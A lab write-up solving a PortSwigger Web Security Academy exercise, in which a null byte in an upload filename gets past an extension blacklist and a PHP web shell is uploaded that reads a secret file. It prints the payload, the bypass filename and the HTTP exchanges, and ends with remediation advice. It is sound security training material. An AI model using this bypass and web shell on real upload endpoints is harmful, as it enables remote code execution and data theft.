# Web shell upload via obfuscated file extension

**Category:** File upload
**Level:** Practitioner
**Mechanism:** Null byte in filename → extension blacklist bypass → PHP web shell

**Lab URL:** https://portswigger.net/web-security/file-upload/lab-file-upload-web-shell-upload-via-obfuscated-file-extension

---

## Vulnerability

The avatar upload blocks PHP files by checking the filename extension, but the check can be bypassed with a URL-encoded null byte. The upload handler treats `.jpg` as the allowed extension, while the server later truncates the filename at the null byte and stores the file as `exploit.php`. Because the uploaded file is served from a web-accessible directory with PHP execution enabled, requesting it runs the web shell.

## Reconnaissance & Exploitation

I logged in as `wiener` and attempted to upload a PHP web shell as my avatar. The application returned `403 Forbidden` and the message **“Sorry, only JPG & PNG files are allowed”**. Adding a `.jpeg` suffix also failed, so the extension check was still rejecting the filename.

```http
POST /my-account/avatar HTTP/2
Content-Type: multipart/form-data; boundary=----WebKitFormBoundary...

Content-Disposition: form-data; name="avatar"; filename="exploit.php.jpeg"
Content-Type: application/octet-stream

<?php echo file_get_contents('/home/carlos/secret'); ?>
```

```http
HTTP/2 403 Forbidden

Sorry, only JPG & PNG files are allowed
Sorry, there was an error uploading your file.
```

I then changed the multipart filename to include a URL-encoded null byte before the allowed `.jpg` extension:

```http
Content-Disposition: form-data; name="avatar"; filename="exploit.php%00.jpg"
```

The upload succeeded. The response named the stored file `avatars/exploit.php`, showing that the null byte and `.jpg` suffix were removed before storage:

```http
HTTP/2 200 OK

The file avatars/exploit.php has been uploaded.
```

I requested the uploaded file directly. The server executed the PHP payload and returned Carlos's secret:

```http
GET /files/avatars/exploit.php HTTP/2
Host: 0a95003904f55b1f810c3eed00b400e3.web-security-academy.net
Cookie: session=<authenticated session>
```

```http
HTTP/2 200 OK
Content-Length: 32

OaMg8FBecZO3378DgVve1YrGdTjBIetS
```

Submitting the secret through the lab banner displayed **“Congratulations, you solved the lab!”**

## Impact

An attacker can bypass the extension blacklist, upload a PHP web shell, and execute code with the privileges of the web process. The demonstrated payload read a sensitive file from the server and returned its contents in the HTTP response.

## Remediation

- Decode and canonicalize filenames before validation, and reject null bytes and other invalid filename characters.
- Validate file types with a strict allowlist and generate server-side filenames with safe extensions.
- Store uploads outside the web root, or configure the upload directory so scripts cannot execute.
- Run the application with least privilege and restrict access to sensitive files.

## References

- **OWASP:** A05:2021 Security Misconfiguration
- **CWE:** CWE-434 (Unrestricted Upload of File with Dangerous Type)

## Notes

- `exploit.php` and `exploit.php.jpeg` were rejected with `403 Forbidden`.
- The URL-encoded null byte in `exploit.php%00.jpg` caused the application to validate the `.jpg` suffix but store the file as `exploit.php`.
- The lab was confirmed solved after submitting the secret returned by the uploaded web shell.